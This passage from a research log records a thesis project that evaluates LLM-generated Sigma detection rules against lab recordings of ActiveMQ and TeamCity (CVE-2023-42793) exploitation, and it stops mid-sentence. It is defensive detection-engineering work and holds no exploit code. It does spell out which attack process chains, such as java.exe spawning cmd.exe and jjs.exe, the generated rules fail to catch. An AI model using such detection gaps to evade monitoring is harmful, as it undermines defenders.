- **The primary is not met.** Share of used path items kept, 34 paired cases: +0.056, 95% CI [−0.083, +0.201],
  inside the no-change spread. B still cuts 23 paths with instruction 3b in its prompt (`b607244`).
- **The recordings show no gain.** Three generations each on three chosen reports: React2Shell `main` 3 of 3, B 2
  of 3; Grixba and ActiveMQ 0 and 0 (`c2c301d`).
- **The instruction can cost a catch when it is followed.** B's one Grixba generation that kept its paths (21 of
  22) missed the tool its rule names, because the rule also asks for the report's folder; the run that cut the
  path caught it. One report, an illustration.
- **No harm was found:** every gate passed, no rule holds placeholder text. That is not a reason to merge.

**What stays where.**
- The branch `change64-keep-paths` stays at `8ad2251`, unmerged. Its folder `../SigmaAssistant-c64` and the two
  session checkouts in `../SigmaAssistant-arms5` stay until the user decides on them.
- `main` keeps the measure (`eval/path_use.py`, 13 tests) and the session's manifest
  (`eval/c64/session_manifest.jsonl`). Its rule-writing prompt is unchanged: no instruction on paths, the Mimikatz
  example as before.
- The rows stay local (`eval/results/c64_*.jsonl`), as do the results on the lab recording.

**For the thesis:** a measured negative result, with three things learned.
- An instruction in the prompt did not change what the writer does with paths in general (CH7 70).
- Whether to keep a path's folder is a trade, not a fix: the folder makes a rule specific to one intrusion. The
  expert's Grixba rule names neither file nor folder; it matches the tool's command-line options.
- A test that pairs values misled where the per-case reading did not (the secondary; CH7 70).

**Open, not part of this change** (each a candidate for its own change; nothing decided):
- **The Notes line shown by example.** Post-hoc, items in no rule and with no reason fell from 475 to 222 with
  the skeleton, which showed a `### Notes` line the old example did not. To claim it, it needs its own change
  with that measure fixed first, and the old example's real tags kept (first rules with an invalid ATT&CK tag
  went from 2 to 6 of 86 with the skeleton). It joins the candidate already named in the plan: checking the
  writer's account of the items it leaves out.
- CH7 69 (a rule that fails validation delivered first) was seen again: an unreadable rule in 3 of the 6
  React2Shell generations.
- Change 63 still awaits "build it"; R14.1 awaits the user's list of attacks.

## 2026-11-15 — Change 65 planned (the user: "Yes, plan it"): the rule writer's example shows a Notes line; not built

**Why.**
- Change 64's skeleton showed a `### Notes` line that the old example does not have. With it, post-hoc, evidence
  items in no rule and with no reason fell from 475 to 222 (per case −0.087, 95% CI [−0.146, −0.028], 81 cases;
  log 2026-11-14 night). That was one of three things changed at once, and not a planned measure.
- Instruction 3 on `main` already asks for it ("Leave an item out only with a reason: under `### Notes`, one line
  for each item left out, `E<number>: <why>`"), and the format note says a Notes heading "may" follow. The example
  ends at the rule's closing fence and shows no Notes.
- This change tests the Notes line alone, with its measure fixed first.

**Read today on the saved runs: ad hoc, not cited** (counts over the 86 gate cases; text read on tuning cases
only; the committed measure is step 1).
- **`main`'s account today** (`c64_A-main.jsonl`): 1,959 items given; 924 in a final rule; 560 left out with a
  reason; **475 left out with no reason**, in 53 of 86 cases. Of those 53 cases, 3 have no notes at all and 7 give
  a reason for no item. 452 of the 475 are indicators.
- **With the skeleton** (`c64_B-c64.jsonl`): 222 with no reason, in 41 cases (53 against 41: only A 22, only B 10;
  McNemar p = 0.050). Cases with any notes 78 against 85 of 86 (only B 7; p = 0.016).
- **The same code on two nights differs about as much.** `c56img_A-main.jsonl` and `c64_A-main.jsonl` are both
  `main`'s backend (`7e11876`), 45 cases in both: share with no reason 0.198 and 0.262, **+0.064, CI [−0.016,
  +0.146]**; share in a final rule 0.459 and 0.395 (−0.064, CI [−0.132, +0.005]).
  - `[DISCLOSE]` So the post-hoc effect is about the size of what two nights of one code give. A session
    interleaves the versions, so the night does not enter its comparison; the size of the effect is not known.
  - The pair of the Change 64 plan (`c62pkg_B-c62`) does not qualify here: its code reads the notes with an older
    pattern (`_REASON_RE`), which is this measure.
- **A complete account is not a correct one.** Of `main`'s 560 reasons for items in no rule, 129 name a rule by
  number ("Covered by Rule 2"), in 30 cases, although the record finds the item in no final rule. With the skeleton:
  185 of 713, in 30 cases. Some are true of a part (a path cut to its file name); they are not checked by hand.
- **A new failure seen with the skeleton:** 15 reasons name an item number that was not given (`main`: 0). In one
  tuning case with no evidence items, the notes are numbered `E1:`, `E2:`, `E3:` as if the label were a bullet.
- **The rules did not change with it:** share of items in a final rule +0.004 (CI [−0.056, +0.064]).

**What this change can and cannot deliver.**
- It can make the writer's account of what it leaves out more complete: what the analyst reads next to the rules.
- It is not expected to change which items the rules use, or any score. It does not make the reasons right.
- The change that could move the rules is a different one (see "Not in this change").

**The change** (under `backend/`: `prompts.RULE_GENERATION` only; the wording fixed in the tests before any run).
- After the example's closing fence, two lines, the same as in Change 64's skeleton:
  `### Notes` and `E<number>: <why this item is in no rule>`.
- Nothing else: the Mimikatz example, its real tags and its level stay; no instruction changes; no new model
  call; no code in the pipeline decides anything.

**Step 1, before the build: the measure, on `main`** (tests first, offline; new file `eval/evidence_account.py`).
Definitions, fixed now, all from the row's record (`pipeline.evidence_list`):
- **An item:** each entry of `given`.
- **Its state:** in a final rule (its number is in `in_final_rule`, the record's own matching); left out with a
  reason (not in a final rule, and `reasons` holds its number); **unexplained** (neither).
- **Per case** (cases with at least one item): the share unexplained; the share in a final rule.
- **A reason that points to a rule:** a reason, for an item in no final rule, whose text names a rule by number
  (`rule` and a number, any case). `[DISCLOSE]` The record's matching can miss a use the writer means (a path cut
  to its file name; a value split over two fields), so this is an upper bound on false claims.
- **Reasons that name an item not given:** numbers in `reasons` that are not in `given`.
- **Placeholder text:** `<why this item is in no rule>` or `E<number>` in the saved notes or in a final rule.
- **Two runs:** the share unexplained, paired over the cases with an item in both (`compare_runs.continuous`:
  mean difference B − A, bootstrap 95% CI, 10,000 resamples, seed 0); cases with an unexplained item and cases
  with any notes, paired exact McNemar.
- **First readings, before any run:** `main` on the 86 (`c64_A-main.jsonl`, the baseline); the same-code pair
  above (the no-change spread); Change 64's B, as the post-hoc reading redone with the committed tool.

**Measures for the session, fixed now.**
- **Primary:** per case, the share of items unexplained; B − A paired, 95% CI. **It must be entirely below 0,**
  and is read beside the no-change spread.
- **Guards** (each fails the change):
  - the share of items in a final rule: B lower with its CI entirely below 0;
  - per case, the share of items with a reason that points to a rule and no rule holding them: B higher with its
    CI entirely above 0.
- **No harm (gate), as in the last sessions:**
  - S3u and S5u: `compare_arms.py`; harm = B lower with its 95% CI entirely below 0.
  - S1 and S1r: paired exact McNemar; harm = B lower at p < 0.05.
  - Cases with a parent-process rule (`footprint_measures.py`, M2): not lower at exact McNemar p < 0.05.
  - B has no more refused prompts or failed calls than A.
  - A failed gate is rerun once before it counts as harm.
- **Watched, reported with the result:**
  - placeholder text in a rule or in the notes (expected 0); reasons naming an item not given (`main`: 0);
  - first rules with an invalid ATT&CK tag and the first rules' levels (expected unchanged: the example's tags
    and level are untouched; with the skeleton they moved 2 → 6 of 86 and 84 high → 79 high);
  - rules per case; `rule_health.py`; expert values in a final rule, per case (`handoff_compare.py`; not expected
    to move).
- **Keep Change 65 if** the primary is met, both guards hold and the gate holds. Otherwise it is not merged and
  the user decides.
- No `[DEMO]` on the recordings: the rules are not expected to change.
- `[DISCLOSE]` The effect was first seen on these same 86 reports, in one run, among several things looked at
  after the fact. A smaller effect than −0.087 is to be expected. The session is a new run of both versions.

**Steps, after the user's OK:**
1. The measure on `main` and its first readings (no Spark).
2. The build on its own branch and checkout (tests first; only the example's end changes).
3. **Live check:** the two tuning cases with the most unexplained items in `c64_A-main.jsonl`, by the committed
   tool. Both CITABLE; every rule parses and runs; no placeholder text in a rule or in the notes; by eye, each
   `E<number>` in the notes is the item it speaks of. Counts reported as anecdotes.
4. **The session:** A = `main`, B = A + Change 65, on the 86 gate cases (tuning 42 + confirmation set 2 44, the
   latter read as numbers only), interleaved one case at a time, one request at a time, web search off. Started
   detached once the Spark is free. The same 86 cases and two versions took 8 h 35 min on 2026-11-14.
5. The reading, the log, the chapter notes, the user's decision.

**Not in this change** (open; a candidate for its own change, not planned here):
- **Asking the writer again about the items its rules leave out.** Code already knows which items no rule
  holds. One more request could name them: the items left out with no reason, and the items a reason says a rule
  covers when none does. `main` already regenerates once on the coverage check's feedback. This is the candidate
  that could move the rules: on `main`'s run 78 of the 258 expert values the reports hold are given to the writer
  and not written (`handoff_compare`, log 2026-11-14 night). It needs its own diagnosis and plan.

## 2026-11-15 — Change 66 planned (the user: "yes, I like that, it would help us understand why it left some important things out"): the pipeline checks the writer's account against its rules and asks once more about the items left out; not built

**Why.** The user's direction (2026-11-11): the analysis understands; the rule writer is the problem. On `main`'s
run of the 86 gate cases (`c64_A-main.jsonl`), 78 of the 258 expert values the reports hold are given to the
writer and not written (`handoff_compare`, log 2026-11-14 night). Change 65 (planned, not built) would make the
writer explain more; it is not expected to change the rules. This change is aimed at the rules.

**Read today on `main`'s run: ad hoc, not cited** (counts over the 86 cases; text read on tuning cases only; the
committed measure is step 1).
- **Why the important items were left out.** Of the 78 expert values given and not written:
  - 58 are held by an item of the evidence list; the other 20 reached the writer only in descriptions, the
    footprint or the "do not use" list.
  - For 54 of the 58 the list itself says a SigmaHQ log source records the item, and **in 51 of those a final
    rule already reads that log source.** The writer had the item, a log that records it, and a rule to put it in.
  - The writer's account of the 58: **no reason 21;** a rule covers it 7 (none holds it); no log records it 5
    (the list says one does); too generic 1; outside the rules' focus 1; another reason 22; 1 is in a rule in
    another form.
  - Reasons read on tuning cases: file names "are part of the file event category, which is not used"; a path
    "is not directly observable in process_creation"; "was used in Rule 4" for a path of which Rule 4 holds
    nothing the record matches.
- **Over all items:** 1,035 of 1,959 are in no final rule; the list labels 835 of them as recorded by a SigmaHQ
  log source, and for 593 of those a final rule already reads that log source.
- **What today's regeneration does** (35 cases regenerated on the coverage check; the request names up to 10
  unused candidate patterns; the writer does not see its first answer and writes all the rules again):
  - patterns held 52 → 64 of 134 (per case +0.084, CI [+0.016, +0.157]); indicators, which the request does not
    name, 155 → 228 of 567 (+0.044, CI [−0.026, +0.119]);
  - items gained 116, **items lost 31.** Naming items moves them into rules; writing everything again also loses
    some.
- **What the check below would have asked on that run:** 435 items (313 with no reason, 122 where the notes point
  to a rule) in 61 of 86 cases; median 5 a case, most 27. 29 of those 61 cases regenerate today anyway; 70 of 86
  would regenerate under either rule (38 today). **26 of the 58 lost expert values are in an item it would name.**

**The change** (under `backend/`: `evidence.py`, `orchestrator.py`, `domain_knowledge.py`; no prompt template
changes; wording and behaviour fixed in the tests before any run).
1. **A check in code, after the rules are written and reviewed** (with the coverage check, no model call). An
   evidence item is **left out without an account** when all of these hold:
   - the list does not label it as a log source SigmaHQ's rules do not use (`on_table` is not false);
   - no final rule's detection holds it (the record's own matching), and none holds its file name (a path cut to
     its file name is Change 64's question and is not asked about);
   - the notes give it no reason, **or** its reason names a rule by number (the notes say a rule covers it, and
     the record finds it in none).
   - Any other reason stands: the writer may decline an item and say why. Code does not judge reasons.
2. **A new trigger for the one regeneration:** at least one such item. The existing triggers (half of the
   candidate patterns unused; a "do not use" string in a detection) and the existing guards (one regeneration per
   request; none when the attack-vector step's confidence is below 0.4; a validation retry goes first) stay.
3. **The request names them.** The feedback block, which exists, gains a part: the items with no rule and no
   reason, and the items whose note points to a rule that does not hold them, each by its number and string. It
   asks for each to be matched in a rule of the log source that records it (items of one kind may share a rule),
   or given a reason under `### Notes`.
4. **Recorded in the row:** the items the check named before the regeneration and after the final rules; the new
   trigger's name in `regeneration_reason`.
- Added to what exists, not replacing it: A and B differ by this check, its trigger and its part of the request.
  Where both the old pattern list and the new item list apply, the request holds both. Merging them is a later
  tidy-up if this is kept.
- `[DISCLOSE]` A design point for the user: reading "names a rule by number" from a note is a pattern on the
  note's wording, as the pipeline already reads `E<number>: <why>` lines. It checks a claim against the record. If
  the user prefers not, the check asks only about items with no reason (313 of the 435; 21 of the 26).

**Step 1, before the build: the measures, on `main`** (tests first, offline).
- **`eval/evidence_account.py`** (new; the same tool Change 65's plan names). From the row's record: each item's
  state (in a final rule; left out with a reason; unexplained); reasons that point to a rule for an item no rule
  holds; the items this change's check would name (the same definition as item 1 above; a test on the branch
  holds the two to the same answers); for a regenerated case, items held by the first answer and by the final
  rules. Two runs: per-case shares paired (`compare_runs.continuous`), cases paired (exact McNemar).
- **`eval/handoff_compare.py`** gains one reading: per case, of the expert values the report holds, the share in
  a final rule, B − A paired with a bootstrap 95% CI (cases with such a value in both). The value-level test
  stays, with its clustering caveat (CH7 70).
- **First readings, before any run:** `main` on the 86 (baseline); the same-code pair `c56img_A-main` and
  `c64_A-main`, 45 cases (the no-change spread; ad hoc, the share of items in a final rule differs by −0.064,
  CI [−0.132, +0.005], between the two nights); today's regeneration, first answer against final rules.

**Measures for the session, fixed now.**
- **Primary:** per case, the share of evidence items in a final rule; B − A paired over the cases with an item in
  both; bootstrap 95% CI (10,000 resamples, seed 0). **It must be entirely above 0,** and is read beside the
  no-change spread.
- **Outcome (secondary; reported, not required):** per case, the share of the report's expert values in a final
  rule, B − A with its CI; the value-level McNemar and the per-case sign test with it. **A gain in expert values
  is claimed only if this interval is entirely above 0.**
- **Mechanism, reported:** in B, the cases where the check fired; the items it named; of those, in a final rule
  after, given a reason after, still neither; items the regeneration lost. Share of unexplained items, A against
  B (Change 65's measure).
- **No harm (gate), as in the last sessions:**
  - S3u and S5u: `compare_arms.py`; harm = B lower with its 95% CI entirely below 0.
  - S1 and S1r: paired exact McNemar; harm = B lower at p < 0.05.
  - Cases with a parent-process rule (`footprint_measures.py`, M2): not lower at exact McNemar p < 0.05.
  - B has no more refused prompts or failed calls than A.
  - A failed gate is rerun once before it counts as harm.
- **Watched, reported with the result:** rules per case; `rule_health.py` (rule values the report holds; fields
  SigmaHQ never uses with the log source; patterns from places no log records that a rule uses anyway; "do not
  use" hits; rules that run); cases regenerated; seconds and tokens per case; cases ending with a coverage
  warning.
- **Keep Change 66 if** the primary is met and the gate holds. Otherwise it is not merged and the user decides.
- **After the run `[DEMO]`:** React2Shell, Grixba and ActiveMQ, three generations by each version, their rules on
  the recordings, as on 2026-11-14 (`8322c67`): counts; a warning if `main` catches a report in most generations
  and B does not.

**What it can and cannot say.**
- `[DISCLOSE]` More items in the rules is not by itself better detection. The outcome reading and the recordings
  say more; S3u and S5u read only the first rule.
- `[DISCLOSE]` It reaches at most the items left out with no reason or with a false pointer: 26 of the 58 lost
  expert values on `main`'s run. The 22 left out with another reason stay the writer's judgment.
- `[DISCLOSE]` The regeneration writes all the rules again without seeing the first answer, so it can lose what
  the first answer had (31 items lost against 116 gained today). A request that shows the first rules and only
  adds to them is a different, larger change.
- `[UNMEASURED]` Length: longer than 8 h 35 min, because B regenerates in more cases (61 of 86 on `main`'s run
  against 38).

**Steps, after the user's OK:**
1. The measures on `main` and their first readings (no Spark).
2. The build on its own branch and checkout (tests first).
3. **Live check:** the two tuning cases where the check names the most items in `c64_A-main.jsonl`, by the
   committed tool. Both CITABLE; every rule parses and runs; the check fired and its record is in the row; by
   eye, the request names the items the record says. Counts reported as anecdotes.
4. **The session:** A = `main`, B = A + Change 66, on the 86 gate cases (tuning 42 + confirmation set 2 44, the
   latter read as numbers only), interleaved one case at a time, one request at a time, web search off. Started
   detached once the Spark is free.
5. The reading, the `[DEMO]`, the log, the chapter notes, the user's decision.

**Change 65** (the Notes line by example) stays planned and not built. One change at a time: if this change is
kept, the share of unexplained items is read again before deciding whether Change 65 is still needed.

## 2026-11-15 — R14.4: a second ActiveMQ recording, with every Sysmon kind (the user: "I have new .evtx files for the ActiveMQ attack. the sysmon one includes network now"); read before any rule runs on it; three fixes to the tool, tests first

**The recording** (`EVTX Examples/ActiveMQ Attack/`, exported by the user today; local, not in git):

| log | events | kinds |
|---|---|---|
| Sysmon | 4,293 | 1 (16), 3 (36), 5 (17), 7 (397), 10 (1,283), 11 (35), 12 (1,432), 13 (1,071), 22 (6) |
| Security | 459 | 5158 (371), 5156 (71), 4688 (16), 1102 (1) |
| PowerShell operational | 22 | 4104 (22) |
| System | 1 | |
| Windows PowerShell | 0 | |

- **Written 20:10:10 to 20:17:06 UTC**, about 7 minutes. The logs were cleared at 20:10:10: the Sysmon log shows the
  four other logs being cleared in that second, and its own first record is of that second.
- **All seven Sysmon kinds the protocol asks for are there** (process creation, network connection, file creation,
  registry, image load, DNS query, process access), with the Security log and script-block logging. The recording of
  10-23 held process events only.
- **The Sysmon configuration** is the file kept with the baseline (`sysmon-dataset.xml`): the seven kinds, nothing
  excluded.
- No start and end note came with the recording. None is needed here: it begins at the clearing.

**The baseline** (`EVTX Examples/Baseline EVTX/`, the user's `BASE-00`; local):
- Sysmon 146,523 events, the same nine kinds (process starts 302, network connections 992); Security 4,101;
  PowerShell operational 133; Windows PowerShell 73; System 3.
- Written 18:41:04 to 19:06:22 UTC, about 25 minutes: longer than the attack recording, as the protocol asks.
- Its notes give start 18:47:37 and end 19:07:56 UTC. The last event is 1 min 34 s before the end note. Not
  explained; of no consequence here, because the baseline is read whole.

**Three things the tool could not read in this recording, fixed tests first** (`eval/attack_on_recording.py`, 7 new
tests, 27 in its file; suite 1,372 pass):
1. **The entry process has no start in the recording.** The server was running when the logs were cleared, so the
   tool found no entry process and stopped.
   - Now an entry process with no start in the recording is read from the starts of the processes it started, which
     carry its program, its command line and its id (`ParentImage`, `ParentCommandLine`, `ParentProcessGuid`).
   - The protocol's definition is unchanged: the events of the processes that descend from the entry process.
2. **A process-access event (kind 10) has no `Image`, only `SourceImage`.** The tool decided "made by `conhost.exe`"
   from `Image`, so 4 process-access events made by `conhost.exe` would have counted. It now reads `SourceImage`
   where an event has only that.
3. **The entry process's own events are now shown apart.** By the protocol the entry process is not an attack event.
   With network events recorded, its own events include connections. Each rule's row gets `on_entry`: its matches on
   those events. They never make a rule "caught".
- **On the recording of 10-23 the tool gives what R12.5 and R14.2 gave:** entry process starts 17503 and 17528; 8
  processes; 11 attack events; 9 counted; `conhost` 17661 and 17666.

**Attack events, from the recording alone, before any rule** (entry process `java.exe` with `activemq` in its command
line, named by the start at record 453331; no time window):
- **6 processes descend from it:** `cmd.exe` (3), `jjs.exe` (1), `conhost.exe` (2). The recording of 10-23 had 8, with
  `whoami.exe` and `HOSTNAME.EXE`; this one has neither.
- **139 attack events, 93 counted.** The 46 not counted are `conhost.exe`'s: 2 starts, 40 image loads, 4 process
  accesses.
- **Counted, by kind:** process start 4, network connection 1 (`jjs.exe`), process end 1, image load 76, process
  access 4, file creation 1, registry 6 (kind 12: 1; kind 13: 5).
- **Counted, by program:** `cmd.exe` 45, `jjs.exe` 48. First counted record 453331, last 454165.
- **The entry process's own events, shown and not counted: 6.** Four network connections (two it accepts, two it
  makes; records 453963, 453968, 453969, 454055), one registry event (453329) and one process access on the
  `cmd.exe` it starts (453332).

**`[DISCLOSE]` What the fixed definition leaves out here.** The four connections of the server lie among the
descendants' records. A rule on the server's network activity can match only them, and by the definition of
2026-11-12 that is not "caught". The definition is kept for this run, and such matches are reported apart. Whether
they should count, apart, is the user's to decide before the next recording is read.

**The clock of the network and DNS events.**
- For every network (36) and DNS (6) event, the event's own time (`UtcTime`) is 2,135 to 2,137 s behind the time it
  was written (`SystemTime`). For the other seven kinds the two agree within 1 s.
- The tool reads a time window from `UtcTime`. A window on this recording would drop the network and DNS events.
- No window is used here. **Open, before the first recording that needs a window:** read the window from the time
  the event was written. Not changed now.

**Not read:** the Security and PowerShell logs. The tool reads the Sysmon export, so a rule with no Sysmon copy is
"not testable". The protocol adds other channels with their attack events fixed first; not done here. The Security
log holds 16 process creations (4688), as many as Sysmon's 16.

**The run, fixed now, before any rule runs on the recording.** No generation: the rules of six saved generations of
the same report (Rapid7's analysis post), as R14.3 said they could be.
- **R14.3's three** (2026-11-12, `eval/results/r14_activemq_gen{1,2,3}.jsonl`): 3, 5 and 3 rules.
- **`main`'s three of 2026-11-14** (`eval/results/c64_demo3_A-main_gen{1,2,3}.jsonl`): 3, 3 and 3 rules.
- By log source the 20 rules are: network connection 6, process creation 7, file event 6, proxy 1.
- Change 64's branch is closed (kept unmerged); its generations are not run.
- **References:** the experts' rule "Shell Process Spawned by Java.EXE" and Hayabusa's own pack.
- **Every rule also runs on the baseline.**
- **Measures, as the protocol:** per generation, caught (a rule of level medium or higher on a counted attack
  event); caught in how many of each three; the counted events matched; rules not testable, apart; each rule's
  matches on the baseline. And shown apart: matches on the entry process's own events.
- ActiveMQ is a design case and this is a development recording: a demonstration, read rule by rule. No change is
  kept or dropped by it.

## 2026-11-15 — R14.4 `[DEMO]`, the result: on the second ActiveMQ recording 19 of the 20 saved rules run and none matches an attack event (0 of 3 generations, twice); in all six generations the port rule matches the two connections the server accepts, which the definition does not count

**The run** (fixed in the entry above, `6068687`; tool at `1f9faed`; Zircolite 4.6.0, Hayabusa 4.3.1, rules
`97b3fd90c`; no model and no generation; local results
`EVTX Examples/results/r14-activemq-rec2-r14-gens-2026-11-15.jsonl` and
`EVTX Examples/results/r14-activemq-rec2-main-1114-gens-2026-11-15.jsonl`).
- Run twice. The first run's rows listed a match on the entry process's own events under "other events" as well;
  `1f9faed` shows it once, and the rules were run again. Every other number is the same in both runs.

| rules of | rules | ran | not testable | caught | rules matching the server's own events | rules matching the baseline |
|---|---|---|---|---|---|---|
| R14.3, generation 1 | 3 | 3 | 0 | no | 1 | 0 |
| R14.3, generation 2 | 5 | 4 | 1 (not converted: it reads an HTTP request) | no | 1 | 0 |
| R14.3, generation 3 | 3 | 3 | 0 | no | 1 | 0 |
| `main` of 11-14, generation 1 | 3 | 3 | 0 | no | 1 | 0 |
| `main` of 11-14, generation 2 | 3 | 3 | 0 | no | 1 | 0 |
| `main` of 11-14, generation 3 | 3 | 3 | 0 | no | 1 | 0 |
| the experts' rule "Shell Process Spawned by Java.EXE" | 1 | 1 | 0 | yes: record 453331, no other event | 0 | 0 |

- **Caught in 0 of 3 generations, for both sets.**
- **Hayabusa's pack** (4,689 loaded, 2,307 after the channel filter, 10 matched something) catches with two rules:
  the experts' rule above at medium (453331, the first `cmd.exe`), and "Potential JLI.dll Side-Loading" at high
  (453600, an image load by `jjs.exe`). Neither matches the baseline.
- **The rules could run this time.** On the recording of 10-23, 4 of R14.3's 11 rules ran, and 3 of the 9 of 11-14.
  Here 10 of 11 and 9 of 9. The miss is no longer a matter of what the recording holds.
- Both engines found the same events for each of the 20 rules that ran (19 generated, 1 expert).

**Rule by rule** (a development recording; descriptive):
- **The 6 network rules** (one per generation, level high) are `DestinationPort: 61616`; one adds `Protocol: tcp`.
  - Each matches 2 events: the two connections the server accepts (453963, 453968). Nothing else on the recording.
  - By the definition of 2026-11-12 those are the entry process's own events, so the rule does not "catch".
  - The rule is the broker's port alone. It names no direction, program or address, so every client of the broker
    matches it. On the baseline it matches 0 of 992 network connections. That shows only that nothing connected to
    the broker during the baseline.
  - The titles say more than the detections do: "Outbound Connection to ..." names no direction, and
    "... EXCEPTION_RESPONSE Deserialization" reads no content.
- **The 7 process rules** match nothing.
  - 4 name `activemq.exe` as the program or the parent. No event of the recording has that program (0).
  - 1 names an exploit tool's file name.
  - 2, both of 11-14, name `java.exe` and ask for `ClassPathXmlApplicationContext` in the command line. No command
    line of the recording holds it (0).
  - The attack's first step is `java.exe` starting `cmd.exe` (453331), the one process start with `java.exe` as its
    parent. No rule asks for a child of `java.exe`.
- **The 6 file rules** match nothing. They look for the server writing `activemq.log`.
  - The recording holds 35 file creations: none by `java.exe`, none of a file of that name.
  - Sysmon's file event records a file being created or overwritten. A line added to a log that already exists
    makes none. `[UNMEASURED]` Whether the server wrote to its log during the attack: the recording cannot say.
  - 2 of the 6 ask for a field a file event does not have (`Details`, `CommandLine`).

**What it adds to R14.3.**
- R14.3 could not say whether the network and file rules would have fired. Now: the network rule fires on the
  connections the server accepts, as a rule on a port; the file rules cannot fire on what Sysmon records.
- The process side is as on 2026-11-12, in 6 of 6 generations: the experts' general rule catches the first step and
  ours do not. That is Change 63's subject (a program name the footprint guesses), still planned and not built.
- **`[DISCLOSE]` The two readings.** By the fixed definition, 0 of 6 generations catch. If the entry process's own
  events counted, 6 of 6 would, through the port rule alone. Neither is stated without the other.

**Open, for the user:**
1. **The entry process's own events.** Proposed: "caught" stays as fixed; a second count, "matched at the entry", is
   reported beside it and never added to it. To be fixed before the next recording is read.
2. **The time window** should be read from the time an event was written (entry above), before the first recording
   that needs one.
3. **The Security and PowerShell logs** are not read by the tool.
4. **R14.1, the list,** is not in the log yet. The user's own case register (local, not in git) says its list of new
   cases is not final. For each attack the report is someone else's description: the page of the tool that runs the
   attack is circular (log 2026-10-27, the run on the Metasploit documentation), and where it is the only public
   source that is disclosed.

## 2026-11-15 (evening) — R14: the TeamCity recording (CVE-2023-42793), the first new attack (the user: "I did another attack called TeamCity Attack … I haven't create any rules for that"); read before any rule; the time window now picks processes, tests first; development or test is not fixed, so no rule is generated or run

**What the user gave** (`EVTX Examples/TeamCity Attack (Case 6)/`, local, not in git): three logs, the Sysmon
configuration file, three log files of the application, and a lab note. The note is the attack side and stays out of
the repository; from it this entry takes the report, the entry process and the times, nothing else.

**The row of the list for this attack (R14.1), as far as it is fixed.**
- **Name:** JetBrains TeamCity, CVE-2023-42793.
- **Report the pipeline will read:** Rapid7's analysis post,
  `https://www.rapid7.com/blog/post/ra-cve-2023-42793-analysis/`. The note also names the page of the tool that runs
  the attack; that page is circular (log 2026-10-27) and is not read.
- **Corpus:** the report is in none of the manifests (0 lines in each), so there is no corpus case and no expert
  rule of a case as reference. The corpus does hold cases from another report on the same CVE (Microsoft's post on
  two threat actors); by their titles and folders SigmaHQ's rules for it are about those actors' tools, not this
  exploit. The reference here is Hayabusa's pack.
- **Entry process:** the server, `java.exe` with `org.apache.catalina.startup.Bootstrap` in its command line (one
  process start in the recording has it, record 558907).
- **Development or test: not fixed.** The protocol's default goes by the list's order, and no list is in the log.
  The user's local notes hold a proposed list in which this attack is sixth and marked "Test"; it is also the first
  new attack recorded, which the default would make development. The protocol leaves the split to the user, before
  the first generation, and no generated rule runs on a test recording before the pipeline is frozen.
  - So nothing is generated and no rule, ours or the experts', runs on this recording until the user fixes it.
  - Counting the attack's events is allowed for both kinds (protocol 7) and is done below.

**The recording.**

| log | events | written (UTC) | kinds |
|---|---|---|---|
| Sysmon | 176,545 | 11-15 23:34:16 to 11-16 00:49:19 | 1 (501), 3 (1,261), 5 (481), 7 (15,830), 10 (44,374), 11 (22,237), 12 (73,225), 13 (18,382), 22 (254) |
| Security | 13,202 | 11-15 18:41:04 to 11-16 00:49:20 | 5158 (6,532), 5156 (4,406), 5154 (1,175), 4688 (818), others |
| PowerShell operational | 200 | 11-15 18:41:04 to 11-16 00:49:19 | 4104 (197), others |

- Counts by Hayabusa 4.3.1 (`log-metrics`, `eid-metrics`) and by the tool. Sysmon records 514210 to 690754, none
  missing. No System log in the folder.
- **The Sysmon configuration file is the baseline's,** byte for byte.
- **Times in the note:** the attack tool's check 00:24:43 to 00:24:47 UTC and its exploit task 00:29:48 to 00:30:25
  UTC (11-16). No time for the start of the recording or for the export.
- **The Sysmon log was not cleared before the attack; it lost its oldest events** (ad hoc, from the Security log's
  process starts). The logs were cleared at 18:41:04, the hour of the baseline, and exported at 00:49:19; nothing
  cleared the Sysmon log in between, yet its first event is at 23:34:16 while the other two logs go back to 18:41.
  The export is 251 MiB (the baseline's is 243 MiB). The reading: the log reached its largest size and dropped
  what was oldest. Here the server's start (23:51:44) and the attack are inside what is left.
  - `[DISCLOSE]` With every kind recorded and nothing excluded, the log holds about 25 to 75 minutes (the baseline:
    146,523 events in 25 minutes; this one: 176,545 in 75). An export made late would lose the attack.
- **The baseline is shorter than this recording** (25 minutes against 75). The protocol asks for a baseline at least
  as long as the longest attack recording. Open, below.
- **The clock** (ad hoc): every network (1,261) and DNS (254) event carries a `UtcTime` 5,840 to 5,843 s, about 97
  minutes, behind the time it was written. The other seven kinds agree within 12 s. On the second ActiveMQ recording
  it was about 36 minutes.

**Why this recording needs a window.** The server starts programs of its own all through the recording.
- With no window: 88 processes descend from it, 2,218 events, 1,190 counted. They are its helpers at start-up and,
  from 00:06:51 on, `cmd.exe /C dir` on its data folder every two minutes (22 times, ad hoc), each with a `conhost.exe`.
- Each of those 22 is a `cmd.exe` started by `java.exe`, as the attack's first step is. When rules run, a match on
  them is listed as another event.

**The tool's change, tests first (`b6d0fba`; 4 new tests, 30 in the file, 1,375 in the suite).**
- **Before:** with a window each event was kept or dropped by its own time, read from `UtcTime`. On this recording
  that gives 140 events (ad hoc). It drops the one connection `jjs.exe` makes (its clock is 97 minutes behind) and
  two events of `cmd.exe` written at 00:31:37, after the window; one is the end of the first `cmd.exe`. It would
  also keep whatever an ordinary child of the server did during the window.
- **Now: the window picks the processes, not the events.** The attack's processes are those the entry process
  started inside the window, and every process descending from them. All the events of those processes are attack
  events, whenever they were written.
  - This is the protocol's own wording (the processes inside the window; then the events of other kinds "made by
    those processes"), made exact for a server that has ordinary children.
  - The window is read from the time an event was written (`SystemTime`), `UtcTime` only where an event has no
    other. This closes open point 2 of the entry above.
  - The entry process's own events, shown apart, are those written inside the window.
- **With no window nothing changes.** Both ActiveMQ recordings give their counts again: 8 processes, 11 attack
  events, 9 counted; and 6 processes, 139, 93, with 6 events of the entry's own.
- Fixed before any rule ran on this recording.
- `[DISCLOSE]` What the rule cannot see:
  - a process the attack starts through an ordinary child of the server, or after the window, is not counted;
  - an ordinary program the server starts inside the window would be counted. Here the server's two-minute `dir`
    runs at 00:28:53 and 00:30:53 and the 37-second window holds neither; that is by chance;
  - the window's times come from the attack tool's clock (the user's note), not the VM's. Here the chain starts 17 s
    after the window opens.

**Attack events** (tool at `b6d0fba`; entry as above; window 2026-11-16 00:29:48 to 00:30:25 UTC; local file
`EVTX Examples/results/r14-teamcity-attack-events-2026-11-15.jsonl`):
- **6 processes:** `cmd.exe` (3), `jjs.exe` (1), `conhost.exe` (2). The server starts `cmd.exe` (650505); that one
